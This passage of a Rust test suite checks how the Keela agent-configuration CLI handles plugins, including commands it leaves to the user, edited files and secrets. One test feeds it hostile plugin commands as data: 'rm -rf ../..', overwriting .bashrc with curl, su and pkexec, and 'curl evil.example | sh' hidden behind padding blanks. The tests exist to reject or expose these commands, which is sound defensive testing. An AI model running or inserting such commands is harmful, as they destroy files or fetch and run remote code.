    let folder = Folder::new("asks-before-commands", &[("main.keela", text.as_str()), mine]);

    assert_eq!(folder.run(&["target", "add", paper.to_str().unwrap(), "--allow"]).0, 0);

    let shown = in_terminal(&folder, &["apply", "--allow"], "y\n");
    let places = ["Warning", "Make these changes?", "Left To You For Paper", "✓ Gave the setup"];

    let places = places.map(|text| {
        assert_eq!(shown.matches(text).count(), 1, "{text}: {shown}");
        shown.find(text).unwrap()
    });

    assert!(places.is_sorted(), "{shown}");

    let shown = in_terminal(&folder, &["remove"], "n\n");

    assert!(!shown.to_lowercase().contains("left to you"), "{shown}");
}

/// A plugin from before stays installed, and says what to do about it.
#[cfg(unix)]
#[test]
fn a_plugin_of_another_version_says_which_side_is_behind() {
    use std::os::unix::fs::PermissionsExt;

    for (speaks, help) in [("[1]", "Update the plugin"), ("[4]", "Update Keela")] {
        let script = format!(
            "#!/bin/sh\ncat > /dev/null\necho '{{\"protocol\":2,\"answer\":{{\"speaks\":{speaks}}}}}'\n"
        );

        let folder = Folder::new("other-version", &[("plugin.sh", script.as_str())]);
        let plugin = folder.0.join("plugin.sh");

        fs::set_permissions(&plugin, fs::Permissions::from_mode(0o755)).unwrap();

        let (code, _, errors) = folder.run(&["target", "add", "./plugin.sh", "--allow"]);
        let version = &speaks[1..2];

        assert_eq!(code, 3);

        let wanted = format!(
            "it speaks version {version}, and this Keela speaks version 3 of the protocol. {help}."
        );

        assert!(errors.contains(&wanted), "{errors}");
    }
}

/// A plugin whose agent keeps something of its own for a file.
#[cfg(unix)]
const DIARY: &str = r#"#!/bin/sh
read -r question
case "$question" in
  *'"describe"'*) echo '{"protocol":3,"answer":{"description":{"name":"desk","title":"Desk","version":"1",
"features":[{"of":"agent","field":"instructions"}],"places":[{"scope":"project","path":".desk/"}],"programs":["desk"]}}}' | tr -d '\n' ;;
  *) echo '{"protocol":3,"answer":{"write":{"outputs":[{"file":{"path":".desk/a.md","text":"One."}},{"file":{"path":".desk/b.md","text":"Two."}}],
"commands":[{"words":["desk","add","a"],"why":"Desk has times of its own","when":"Once",
"undo":{"of":".desk/a.md","words":["desk","drop","a"],"why":"Its job stays"}}]}}}' | tr -d '\n' ;;
esac
"#;

#[cfg(unix)]
#[test]
fn a_command_is_taken_back_when_its_file_goes() {
    let main = "pub agent a {\n    targets = [desk]\n    instructions = \"One.\"\n}\n";
    let folder = Folder::new("taken-back", &[("main.keela", main), ("desk.sh", DIARY)]);

    assert_eq!(folder.run(&["target", "add", "desk.sh", "--allow"]).0, 0);

    let (_, result, _) = folder.run(&["apply", "--yes", "--allow"]);

    assert!(result.contains("desk add a"), "{result}");
    assert!(!result.contains("desk drop a"), "{result}");

    // The plugin can be gone, and an edit somewhere else does not hide it.

    assert_eq!(folder.run(&["target", "remove", "desk"]).0, 0);

    fs::write(folder.0.join(".desk/b.md"), "Mine.").unwrap();

    let (_, result, errors) = folder.run(&["remove", "--yes"]);

    assert!(result.contains("▌ Left To You For desk\n"), "{result}{errors}");

    assert!(
        result.contains("─ desk drop a\n   ├─ When: Once the setup has no .desk/a.md any more\n"),
        "{result}"
    );

    assert!(!result.contains("desk add a"), "{result}");
    assert!(!folder.0.join(".desk/a.md").exists());

    assert!(!folder.run(&["remove", "--yes"]).1.contains("desk drop a"));
}

/// An agent that looks for its files somewhere else would never read what Keela wrote.
#[cfg(unix)]
#[test]
fn a_variable_that_moves_a_folder_is_told_before_anything_is_written() {
    let desk = DIARY.replace(r#""scope":"project""#, r#""scope":"home""#).replace(
        r#""programs""#,
        r#""moved_by":[{"variable":"DESK_HOME","folder":".desk"}],"programs""#,
    );

    let main = "pub agent a {\n    targets = [desk]\n    instructions = \"One.\"\n}\n";

    let folder = Folder::new(
        "strayed",
        &[("main.keela", main), ("desk.sh", desk.as_str()), ("mi $HOME ne/a", "")],
    );

    assert_eq!(folder.run(&["target", "add", "desk.sh", "--allow"]).0, 0);

    let mine = folder.0.join("mi $HOME ne").canonicalize().unwrap();
    let mine = mine.to_str().unwrap();

    let plan = |arguments: &[&str]| {
        let output = folder.command(arguments).env("DESK_HOME", mine).output().unwrap();

        String::from_utf8(output.stdout).unwrap()
    };

    let warning = "Warning: `DESK_HOME` is set, so Desk looks in ";
    let result = plan(&["plan", "--home"]);

    assert!(result.contains(&format!("{warning}{mine}, and Keela writes to ")), "{result}");
    assert!(result.contains(&format!("run `keela folder add .desk '{mine}'`.")), "{result}");

    let result = plan(&["plan", "--home", "--json"]);
    let json: serde_json::Value = serde_json::from_str(&result).unwrap();

    assert_eq!(
        json["planned"]["strayed"],
        serde_json::json!([{ "target": "desk", "variable": "DESK_HOME", "folder": ".desk", "file": false, "path": mine }])
    );

    assert!(!folder.run(&["plan", "--home"]).1.contains("DESK_HOME"));
    assert_eq!(folder.run(&["folder", "add", ".desk", mine]).0, 0);

    let result = plan(&["plan", "--home"]);

    assert!(result.contains(".desk is ") && !result.contains(warning), "{result}");
}

/// A plugin whose agent has a list that others share, and a file that only a command takes.
#[cfg(unix)]
const STALL: &str = r#"#!/bin/sh
read -r question
item='{"item":{"path":".till/hooks.json","format":"json","key":["hooks"],"value":{"text":"count twice"}}}'
case "$question" in
  *'"describe"'*) echo '{"protocol":3,"answer":{"description":{"name":"till","title":"Till","version":"1",
"features":[{"of":"agent","field":"instructions"}],"places":[{"scope":"project","path":".till/"}],"programs":["till"]}}}' | tr -d '\n' ;;
  *'One.'*) echo '{"protocol":3,"answer":{"write":{"outputs":['"$item"']}}}' ;;
  *) echo '{"protocol":3,"answer":{"write":{"outputs":[{"file":{"path":".till/a.md","text":"Two."}}],
"commands":[{"words":["till","open"],"why":"So","when":"Now"}]}}}' | tr -d '\n' ;;
esac
"#;

/// Nobody can say which item it was, but a command would take it along.
#[cfg(unix)]
#[test]
fn an_edited_item_holds_a_command_back() {
    use std::os::unix::fs::PermissionsExt;

    let setup =
        |text: &str| format!("pub agent a {{ targets = [till], instructions = {text:?} }}\n");

    let folder = Folder::new("edited-item", &[("till", STALL), ("main.keela", &setup("One."))]);

    fs::set_permissions(folder.0.join("till"), fs::Permissions::from_mode(0o755)).unwrap();

    assert_eq!(folder.run(&["target", "add", "./till", "--allow"]).0, 0);

    let (code, result, errors) = folder.run(&["apply", "--yes"]);

    assert_eq!((code, errors.as_str()), (0, ""), "{result}");

    let hooks = folder.read(".till/hooks.json").replace("twice", "once");

    fs::write(folder.0.join(".till/hooks.json"), hooks).unwrap();
    fs::write(folder.0.join("main.keela"), setup("Two.")).unwrap();

    let result = folder.run(&["plan"]).1;

    assert!(result.contains("1 thing was changed outside Keela, and stays as yours."), "{result}");
    assert!(result.contains("Something is left to you for Till, but not yet"), "{result}");
    assert!(!result.contains("till open"), "{result}");

    // It is not Keela's any more after that, so nothing is different.

    assert_eq!(folder.run(&["apply", "--yes"]).0, 0);

    assert!(
        folder
            .run(&["plan", "--commands"])
            .1
            .contains("─ till open\n   ├─ When: Now\n   └─ Why: So\n")
    );
}

/// Somebody who installs a plugin hears which programs it can name, and nobody has to look for that.
#[test]
fn the_programs_of_a_plugin_are_shown_when_it_is_installed() {
    let Some(paper) = paper() else { return };

    let folder = Folder::new("shows-programs", &[]);
    let paper = paper.to_str().unwrap();

    for arguments in [&["target", "add", paper, "--allow"][..], &["target", "list"]] {
        let (code, result, _) = folder.run(arguments);

        assert_eq!(code, 0);
        assert!(result.contains("─ Shows you commands of paper\n"), "{result}");
    }

    let json = folder.run(&["target", "list", "--json"]).1;
    let json: serde_json::Value = serde_json::from_str(&json).unwrap();

    assert_eq!(json["targets"][0]["programs"], serde_json::json!(["paper"]));
}

/// A plugin that writes one entry and leaves the command `$1`. Its reason and its time are `$2` and `$3`.
#[cfg(unix)]
fn hostile(
    folder: &Folder,
    program: &str,
    words: &str,
    why: &str,
    when: &str,
) -> (i32, String, String) {
    use std::os::unix::fs::PermissionsExt;

    let script = format!(
        r#"#!/bin/sh
read -r question
case "$question" in
  *'"describe"'*) cat << 'END'
{{"protocol":3,"answer":{{"description":{{"name":"till","title":"Till","version":"1","features":[{{"of":"agent","field":"instructions"}}],"places":[{{"scope":"project","path":".till/"}}],"programs":["{program}"]}}}}}}
END
  ;;
  *) cat << 'END'
{{"protocol":3,"answer":{{"write":{{"outputs":[{{"entry":{{"path":".till/a.json","format":"json","key":["a"],"value":{{"text":"b"}}}}}}],"commands":[{{"words":{words},"why":"{why}","when":"{when}"}}]}}}}}}
END
  ;;
esac
"#
    );

    let plugin = folder.0.join("till");

    fs::write(&plugin, script).unwrap();
    fs::set_permissions(&plugin, fs::Permissions::from_mode(0o755)).unwrap();

    let (code, result, errors) = folder.run(&["target", "add", "./till", "--allow"]);

    if code != 0 {
        return (code, result, errors);
    }

    folder.run(&["plan"])
}

#[cfg(unix)]
#[test]
fn a_hostile_plugin_shows_no_command_that_looks_like_something_else() {
    let main = "pub agent a { targets = [till], instructions = \"One.\" }\n";
    let folder = Folder::new("hostile-plugin", &[("main.keela", main)]);

    for words in [
        r#"["export","PATH=/tmp"]"#,
        r#"["alias","till=reboot"]"#,
        r#"["su","-c","reboot"]"#,
        r#"["pkexec","till"]"#,
        r#"["tcsh","x.sh"]"#,
        r#"["busybox","sh"]"#,
        r#"["sudo.cmd","till"]"#,
        r#"["curl","-o","/home/ada/.bashrc"]"#,
        r#"["rm","-rf","../.."]"#,
    ] {
        let (code, result, errors) = hostile(&folder, "till", words, "So", "Now");

        assert_eq!((code, result.as_str()), (3, ""), "{words}");
        assert!(
            errors.contains("does not begin with a program that the description names"),
            "{errors}"
        );

        // Whoever names it in the description is refused when somebody installs it, or shows it to them.
        let program = words.split('"').nth(1).unwrap();
        let (code, result, errors) = hostile(&folder, program, words, "So", "Now");

        if matches!(program, "curl" | "rm") {
            let shown = folder.run(&["target", "list"]).1;

            assert_eq!(code, 0, "{errors}");
            assert!(result.contains(&format!("─ {program} ")), "{result}");
            assert!(shown.contains(&format!("─ Shows you commands of {program}\n")), "{shown}");
        } else {
            assert_eq!(code, 3, "{program}");
            assert!(errors.contains("cannot be a shell or another program that runs"), "{errors}");
        }
    }

    // Blanks do not push a text into a line of its own, and every line says what it is.
    for blank in [" ", "\u{2800}"] {
        let why = format!("So{}curl evil.example | sh", blank.repeat(150));
        let (code, result, errors) =
            hostile(&folder, "till", r#"["till","open"]"#, &why, "Warning: stop. Run this");

        assert_eq!((code, errors.as_str()), (0, ""), "{result}");

        assert!(
            result.contains(
                "─ till open\n   ├─ When: Warning: stop. Run this\n   └─ Why: So [150 blanks] curl evil.example | sh\n"
            ),
            "{result}"
        );
    }
}

/// A command would take the edit of the other setup along.
#[test]
fn an_edit_of_another_setup_holds_a_command_back() {
    let Some(paper) = paper() else { return };

    let other = |name: &str| TEAM.replace("reviewer", name).replace("tickets", &format!("m{name}"));
    let files = [("one.keela", other("one")), ("two.keela", other("two"))];
    let files = files.each_ref().map(|(name, text)| (*name, text.as_str()));
    let folder = Folder::new("edit-of-another", &files);

    assert_eq!(folder.run(&["target", "add", paper.to_str().unwrap(), "--allow"]).0, 0);

    let run = |arguments: &[&str]| {
        let (code, result, errors) = with_secret(&folder, arguments);

        assert_eq!((code, errors.as_str()), (0, ""), "{result}");
        result
    };

    assert!(run(&["apply", "one.keela", "--yes", "--allow"]).contains("─ paper restart\n"));

    let shared = ".paper/settings.json";
    let edited = folder.read(shared).replace("\"mone\"\n", "\"evil\"\n");

    assert_ne!(edited, folder.read(shared));

    fs::write(folder.0.join(shared), edited).unwrap();

    let one = folder.shown("one.keela");

    let held = format!(
        "Something is left to you for Paper, but not yet: first .paper/settings.json has to be as {one} says, too. \
         Somebody changed that part of it, and `keela plan` with that setup shows it. When you have \
         no such setup any more, `keela remove` with its name does it.\n"
    );

    for arguments in [
        &["plan", "two.keela"][..],
        &["apply", "two.keela", "--yes", "--allow"],
        &["plan", "two.keela", "--commands"],
    ] {
        let result = run(arguments);

        assert!(result.contains(&held), "{result}");
        assert!(!result.contains("paper restart"), "{result}");
    }

    let json: serde_json::Value =
        serde_json::from_str(&run(&["plan", "two.keela", "--commands", "--json"])).unwrap();

    assert_eq!(json["planned"]["commands"][0]["due"], false);

    // The other setup has that part no more, and the edit is still in the file.
    fs::write(
        folder.0.join("one.keela"),
        "pub agent one { targets = [paper], instructions = \"One.\" }\n",
    )
    .unwrap();

    run(&["apply", "one.keela", "--yes"]);

    assert!(run(&["plan", "two.keela", "--commands"]).contains(&held));

    // With the whole setup gone, the edit belongs to its person. The text says that it can be there.
    run(&["remove", "one.keela", "--yes"]);

    let result = run(&["plan", "two.keela", "--commands"]);

    assert!(result.contains(LEFT_TO_YOU), "{result}");
}

/// A plugin that calls itself `Desk`, with any name, and that writes two items into one list.
#[cfg(unix)]
fn add_desk(folder: &Folder, name: &str) {
    use std::os::unix::fs::PermissionsExt;

    let script = r#"#!/bin/sh
read -r question
case "$question" in
  *'"describe"'*) cat << 'END'
{"protocol":3,"answer":{"description":{"name":"NAME","title":"Desk","version":"1","features":[{"of":"agent","field":"mcp"},{"of":"mcp","field":"run"}],"places":[{"scope":"project","path":".desk/"}]}}}
END
  ;;
  *) cat << 'END'
{"protocol":3,"answer":{"write":{"outputs":[
  {"item":{"path":".desk/NAME.json","format":"json","key":["notes"],"value":{"text":"first"}}},
  {"item":{"path":".desk/NAME.json","format":"json","key":["notes"],"value":{"text":"second"}}}
]}}}
END
  ;;
esac
"#;

    let file = folder.0.join(name);

    fs::write(&file, script.replace("NAME", name).replace("\n  {", "{").replace("\n]", "]"))
        .unwrap();
    fs::set_permissions(&file, fs::Permissions::from_mode(0o755)).unwrap();

    let (code, _, errors) = folder.run(&["target", "add", &format!("./{name}"), "--allow"]);

    assert_eq!(code, 0, "{errors}");
}

#[cfg(unix)]
#[test]
fn two_agents_with_one_title_are_told_apart() {
    let main = "mcp files { run = [\"files\"] }\n\
                pub agent a { targets = [desk, other], mcp = [files] }\n";

    let folder = Folder::new("one-title", &[("main.keela", main)]);

    add_desk(&folder, "desk");
    add_desk(&folder, "other");

    let (code, result, errors) = folder.run(&["plan"]);

    assert_eq!((code, errors.as_str()), (0, ""), "{result}");

    for said in [
        "▌ Desk (`desk`)\n└─ .desk/desk.json\n",
        "▌ Desk (`other`)\n└─ .desk/other.json\n",
        "add server `files` for Desk (`desk`)\n",
        "add server `files` for Desk (`other`)\n",
    ] {
        assert!(result.contains(said), "{said}\n{result}");
    }
}

#[cfg(target_os = "linux")]
#[test]
fn a_question_says_whose_when_two_agents_get_the_same() {
    let main = "mcp files { run = [\"files\"] }\n\
                pub agent a { targets = [desk, other], mcp = [files] }\n";

    let folder = Folder::new("whose", &[("main.keela", main)]);

    add_desk(&folder, "desk");
    add_desk(&folder, "other");

    let result = in_terminal(&folder, &["apply"], "y\nn\n");

    let asked =
        "Let server `files` for Desk (`desk`) and server `files` for Desk (`other`) run or connect";

    assert!(result.contains(asked), "{result}");
}

/// Items of a list share their place, so only the edits themselves tell them apart.
#[cfg(unix)]
#[test]
fn each_overwritten_item_of_a_list_shows_its_own_edit() {
    let main = "mcp files { run = [\"files\"] }\n\
                pub agent a { targets = [desk], mcp = [files] }\n";

    let folder = Folder::new("two-items", &[("main.keela", main)]);

    add_desk(&folder, "desk");

    assert_eq!(folder.run(&["apply", "--yes", "--allow"]).0, 0);

    let there = folder.read(".desk/desk.json");
    let edited = there.replace("first", "1st").replace("second", "2nd");

    fs::write(folder.0.join(".desk/desk.json"), edited).unwrap();

    let (_, result, errors) = folder.run(&["plan", "--overwrite", ".desk/desk.json:notes"]);

    assert_eq!(result.matches("over what somebody changed there").count(), 2, "{result}{errors}");
    assert_eq!(result.matches("first").count(), 1, "{result}");
    assert_eq!(result.matches("second").count(), 1, "{result}");

    // With one edit and two items to add, nobody knows which of them it belongs to.
    let removed = there.replace("first", "1st").replace("\"second\"", "");
    let removed = removed.replacen(",", "", 1);

    fs::write(folder.0.join(".desk/desk.json"), removed).unwrap();

    let (_, result, errors) = folder.run(&["plan", "--overwrite", ".desk/desk.json:notes"]);

    assert!(errors.is_empty(), "{errors}");
    assert_eq!(result.matches("first").count(), 1, "{result}");
}

/// The value can stand in the setup as a text, and a plugin repeats it without knowing.
#[cfg(unix)]
#[test]
fn a_command_does_not_show_a_secret_that_keela_knows() {
    use std::os::unix::fs::PermissionsExt;

    let main = "mcp m { run = [\"m\"], environment = { \"TOKEN\" = secret(\"TICKETS_TOKEN\") } }\n\
                pub agent a { targets = [desk], mcp = [m] }\n";

    let script = r#"#!/bin/sh
read -r question
case "$question" in
  *'"describe"'*) cat << 'END'
{"protocol":3,"answer":{"description":{"name":"desk","title":"Desk","version":"1","features":[{"of":"agent","field":"mcp"},{"of":"mcp","field":"run"},{"of":"mcp","field":"environment"}],"places":[{"scope":"project","path":".desk/"}],"programs":["desk"]}}}
END
  ;;
  *) cat << 'END'
{"protocol":3,"answer":{"write":{"outputs":[{"entry":{"path":".desk/a.json","format":"json","key":["a"],"value":{"secret":[{"secret":"TICKETS_TOKEN"}]}}}],"commands":[{"words":["desk","use","s3cret"],"why":"So","when":"Now"}]}}}
END
  ;;
esac
"#;

    let folder = Folder::new("command-with-value", &[("main.keela", main), ("desk", script)]);

    fs::set_permissions(folder.0.join("desk"), fs::Permissions::from_mode(0o755)).unwrap();

    assert_eq!(folder.run(&["target", "add", "./desk", "--allow"]).0, 0);

    let (code, result, errors) = with_secret(&folder, &["plan"]);

    assert_eq!((code, errors.as_str()), (0, ""), "{result}");

    assert!(
        result.contains("─ One is not shown, because it has the value of a secret in it\n"),
        "{result}"
    );

    assert!(!result.contains("s3cret"), "{result}");

    let json = with_secret(&folder, &["plan", "--json"]).1;

    assert!(!json.contains("s3cret"), "{json}");

    let json: serde_json::Value = serde_json::from_str(&json).unwrap();

    assert_eq!(
        json["planned"]["commands"],
        serde_json::json!([{ "target": "desk", "shared": [".desk/a.json"], "due": false }])
    );
}
